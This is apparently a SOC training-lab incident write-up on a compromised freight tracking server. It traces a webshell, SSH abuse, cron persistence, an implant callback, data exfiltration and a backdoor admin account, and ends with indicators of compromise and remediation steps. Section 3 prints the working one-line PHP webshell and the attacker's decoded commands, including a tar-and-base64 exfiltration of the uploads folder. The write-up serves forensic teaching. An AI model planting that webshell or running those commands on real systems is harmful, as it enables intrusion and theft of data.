# Midnight Upload: SOC Lab Write-up

**Host:** hf-web-01 (Halvorsen Freight tracking server)  
**Incident date:** 2026-12-01  
**Timezone:** UTC  
**Source:** Analyst notes from the SOC simulator lab

## 1. Incident summary

An attacker abused the driver-signature upload form (finding HF-PT-07), which accepted any file type, to plant a PHP webshell. The attacker also used password-based SSH access to the `deploy` account. During an approximately nine-minute session, the attacker planted a webshell, scheduled callback, hidden implant, and a new sudo-enabled account with its own SSH key, then exfiltrated an archive of the driver-signature uploads.

The server was due to be rebuilt from backup. The investigation therefore emphasizes removing every attacker foothold from the backup, not only from the live host.

### Key findings

| Finding | Evidence |
|---|---|
| Webshell | `/var/www/html/uploads/pod-HF-88412.php`, owned by `www-data`, created at 02:18:03 |
| Execution path | nginx passed every filename ending in `.php` to PHP-FPM; PHP was not disabled under `/uploads` |
| Data theft | At 02:21:12, a 120,460-byte response returned a base64-encoded tar archive of the uploads folder |
| Exposed signatures | 51 `.png` signatures were present when the archive was taken |
| SSH configuration | `/etc/ssh/sshd_config.d/40-hf.conf` enabled password authentication; its value was read first |
| Callback | `203.0.113.86:4444` |
| External SSH session | `deploy` from `203.0.113.47`, 02:14:09–02:23:01 |
| Last write before logout | `/home/svc-backup/.ssh/authorized_keys` at 02:21:47 |
| Extra administrator | `svc-backup`, added to the `sudo` group |

## 2. Timeline

All times are UTC on 2026-12-01.

- **01:47:40** — Nuclei scanner at `192.0.2.143` POSTed to `/upload.php`. Reconnaissance is noted, but the write-up does not prove it was the same actor.
- **02:14:09** — Password-based SSH login as `deploy` from `203.0.113.47`.
- **02:14:40** — `deploy`'s `.bash_history` was written.
- **02:16:44** — Account-related files including `/etc/passwd`, `/etc/shadow`, and `/etc/group` changed.
- **02:17:23** — Hidden implant `/tmp/.X11-unix/.kworker` was written.
- **02:18:03** — A POST to `/upload.php` from `127.0.0.1` created `pod-HF-88412.php`.
- **02:18:40** — First webshell command: `id`.
- **02:19:20** — `/usr/local/sbin/php-sessionclean` was written.
- **02:19:41** — `/etc/cron.d/php-sess-gc` was written.
- **02:20:13** — The attacker checked that the implant existed.
- **02:20:51** — The implant was copied to `/var/tmp/.font-unix/fc-cache`.
- **02:21:12** — The uploads archive was returned (120,460 bytes).
- **02:21:30** — `fc-cache` was launched in the background with callback `203.0.113.86:4444`.
- **02:21:47** — `/home/svc-backup/.ssh/authorized_keys` was written.
- **02:23:01** — The attacker disconnected.

## 3. Investigation and evidence

### Step 1 — Identify what the upload form allowed

The investigation checked the upload directory for non-PNG files:

```bash
ls -l /var/www/html/uploads | grep -v png
```

The nginx server block showed a PHP location rule that passed names ending in `.php` to PHP-FPM:

```nginx
location ~ \.php$ {
    include snippets/fastcgi-php.conf;
    fastcgi_pass unix:/run/php/php8.3-fpm.sock;
}
```

There was no separate `/uploads` rule disabling PHP. The planted file contained:

```php
<?php /* image thumbnail cache */ if(isset($_REQUEST['t'])) {@system(base64_decode($_REQUEST['t']));} ?>
```

The `t` parameter was read from the request, Base64-decoded, and passed to `system()`. The comment disguised its purpose; there was no password check. File metadata showed owner `www-data`, size 104 bytes, mode 0644, and creation/modification time 02:18:03.

**Finding:** `pod-HF-88412.php` was a one-line PHP webshell in the uploads directory.

### Step 2 — Tie the webshell to its use

The nginx access log was filtered for requests containing `?t=`:

```bash
cat access.log.1 | grep '?t='
```

The requests came from `192.0.2.249` with user agent `curl/8.11.1`. The write-up decoded the logged Base64 values and identified these actions:

- **02:18:40:** `id`
- **02:20:13:** `ls -l /tmp/.X11-unix/.kworker`
- **02:20:51:** Copy the implant to `/var/tmp/.font-unix/fc-cache`
- **02:21:12:** `tar -czf - -C /var/www/html uploads | base64 -w0`
- **02:21:30:** Launch `fc-cache` in the background with callback `203.0.113.86:4444`

The 02:18:03 upload originated from `127.0.0.1`, consistent with someone already on the server submitting to its own form. This fits the SSH session identified later in the investigation.

### Step 3 — Count the signatures in the stolen archive

The archive request at 02:21:12 returned the uploads folder. The signature count was checked with:

```bash
find /var/www/html/uploads -name '*.png' ! -newermt '2026-12-01 02:21:12' | wc -l
```

The result was **51**. The write-up notes that `*.png` is the correct pattern; `.*png` matches hidden files and returned zero.

**Finding:** 51 signatures were present in the folder when the archive was taken. The 120,460-byte response and decoded tar command support reporting these signatures as taken.

### Step 4 — Identify the SSH setting that enabled password login

The SSH configuration included files in name order. For `PasswordAuthentication`, the first value read wins.

- `40-hf.conf`: `PasswordAuthentication yes` — read first and effective.
- `50-cloudimg-settings.conf`: no PasswordAuthentication line.
- `60-cloudimg-settings.conf`: `no` — read later and ignored.
- `70-ravn-emergency.conf`: `yes` — also later and ignored, but still requires cleanup.

Useful verification commands:

```bash
grep -i passwordauthentication /etc/ssh/sshd_config.d/*.conf
sudo sshd -T | grep -i passwordauthentication
```

**Finding:** `40-hf.conf` was the effective configuration file identified by the lab.

### Step 5 — Find the scheduled callback

The investigation checked system-wide cron entries and the associated script:

```bash
ls -l /etc/cron.d
dpkg -S /etc/cron.d/NAME
cat /etc/cron.d/NAME
cat /usr/local/sbin/php-sessionclean
```

The script `/usr/local/sbin/php-sessionclean`, disguised as PHP session cleanup, decoded a Base64 callback address and executed the hidden implant if it was executable. The decoded address was `203.0.113.86:4444`.

**Finding:** The persistence chain consisted of:

- Cron file: `/etc/cron.d/php-sess-gc`
- Script: `/usr/local/sbin/php-sessionclean`
- Implant: `/tmp/.X11-unix/.kworker`
- Disguised implant copy: `/var/tmp/.font-unix/fc-cache`
- Callback: `203.0.113.86:4444`

The write-up recommends blocking the callback address and searching for other hosts that communicated with it.

### Step 6 — Reconstruct the attacker's session and final changes

Authentication logs were compared to pair login and logout events. The external password-based session was `deploy` from `203.0.113.47`, from 02:14:09 until 02:23:01. Other listed logins were identified as driver-range, internal, or administrator key-based sessions.

A filesystem time-window search identified the webshell, implant, cron script, cron entry, and disguised implant copy. The investigation also inspected `homes.tgz` because the analyst could not read other users' home directories directly.

The archive showed `/home/svc-backup/.ssh/authorized_keys` written at **02:21:47**, after the data theft and implant launch. The write-up highlights this as a critical recovery risk: restoring a backup containing this key could give the attacker SSH access again, even after removing the webshell and cron job.

### Step 7 — Identify the extra administrator

The sudo group entry was:

```text
sudo:x:27:ubuntu,kjohansen,jberg,svc-backup
```

The account `svc-backup` had a home directory, an SSH key, and sudo rights, all created during the attack window.

**Finding:** `svc-backup` was the extra attacker-created administrator identified by the lab. The write-up recommends confirming against the known administrator list before deleting accounts.

## 4. Footholds to remove from the backup before rebuild

1. Webshell: `/var/www/html/uploads/pod-HF-88412.php`.
2. Upload weakness HF-PT-07: restrict uploads to PNG, validate file content, store uploads outside the web root, or disable PHP in `/uploads`.
3. Password SSH settings: remove the effective line in `40-hf.conf` and review `70-ravn-emergency.conf`.
4. Cron callback: `/etc/cron.d/php-sess-gc` and `/usr/local/sbin/php-sessionclean`.
5. Implants: `/tmp/.X11-unix/.kworker` and `/var/tmp/.font-unix/fc-cache`.
6. Account persistence: remove the unauthorized `svc-backup` account, its home directory, sudo membership, and `authorized_keys`.
7. Review the `deploy` account and its credentials because the attacker logged in using its password.

## 5. Indicators of compromise

| Indicator | Context |
|---|---|
| `203.0.113.47` | SSH login source for `deploy` |
| `192.0.2.249` | Webshell requests using `curl/8.11.1` |
| `203.0.113.86:4444` | Implant callback |
| `192.0.2.143` | Nuclei scan; relationship to the attacker unproven |
| `pod-HF-88412.php` | PHP webshell |
| `.kworker` | Hidden implant |
| `fc-cache` | Disguised implant copy |
| `php-sessionclean` | Callback launcher script |
| `php-sess-gc` | Cron persistence file |

## 6. Evidence handling notes

- Hash and stat files before touching them (for example, with `sha256sum`).
- Never open a planted file in a browser or execute it; inspect it as text and decode Base64 values without running them.
- Correlate nginx logs, authentication logs, file timestamps, and account changes to connect activity across evidence sources.
- The write-up notes that Base64 values were read from screenshots and should be re-decoded to confirm exact wording before formal submission.
- The Nuclei scan is recorded as reconnaissance, but the evidence does not establish that it was the same actor.

---

*Training-lab investigation. Findings and timestamps are presented as recorded in the supplied SOC simulator write-up.*
